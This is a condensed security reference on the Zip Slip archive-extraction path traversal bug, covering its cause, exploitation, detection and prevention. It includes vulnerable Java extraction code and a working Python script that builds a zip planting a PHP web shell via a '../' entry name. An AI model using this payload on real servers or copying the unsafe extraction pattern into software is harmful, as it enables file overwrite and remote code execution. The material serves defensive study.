# Zip Slip - archive-extraction path traversal (Snyk research)
Source: https://security.snyk.io/research/zip-slip-vulnerability (+ https://github.com/snyk/zip-slip-vulnerability)
Scraped: 2026-11-29 (reference distilled)

## What
A WRITE-side traversal: when an app extracts a user-supplied archive (zip/tar/jar/war/apk/rar/7z) and builds the output path by joining the extraction dir + the entry's NAME without validating it, a crafted entry name like `../../../../home/user/.ssh/authorized_keys` (or `..\..\` on Windows) writes OUTSIDE the target dir -> overwrite arbitrary files -> often RCE.

## Root cause
```java
// vulnerable: entry name used as-is
File out = new File(destDir, entry.getName());
FileOutputStream fos = new FileOutputStream(out);  // entry.getName() = "../../../etc/cron.d/x"
```
Entry names are attacker-controlled metadata inside the archive; most zip/tar libraries do NOT sanitize them. Affected historically: many Java libs, Node (adm-zip, unzipper), Python (tarfile - CVE-2007-4559, pre-3.12 extractall), Go, Ruby, .NET.

## Exploitation -> RCE
Write a file to a location that grants execution: a web-root script (`../../var/www/html/shell.php`), a startup/cron file (`../../etc/cron.d/evil`), `~/.ssh/authorized_keys`, `.bashrc`, a config the app reloads, or OVERWRITE an existing app binary/jar. The archive looks normal; only the traversal entry is malicious.

## Build a malicious archive
```python
import zipfile
z = zipfile.ZipFile('evil.zip','w')
z.writestr('../../../../var/www/html/shell.php', '<?php system($_GET["c"]); ?>')
z.close()
```
(tar: set the member name with the traversal.)

## Detection
Any "import/upload a zip/backup/theme/plugin/export" feature that extracts server-side. Test an archive whose entry name contains `../`. Impact = arbitrary file WRITE (vs read for classic traversal).

## Prevention
Before writing each entry: resolve the canonical output path and verify it starts with the (canonical) destination dir - reject entries that escape. Python 3.12+: `tarfile.extractall(filter='data')`. Don't trust entry names; strip/validate them.

## Lesson / pattern
Path traversal has a WRITE twin: archive extraction. `../` in an archive entry name overwrites files outside the target dir -> RCE via web-shell / cron / ssh key / binary overwrite. Same fix as read-side traversal: canonicalize the full output path and verify the base-dir prefix per entry. Mirror-cross-ref: file-upload (the other write-primitive -> RCE bug).
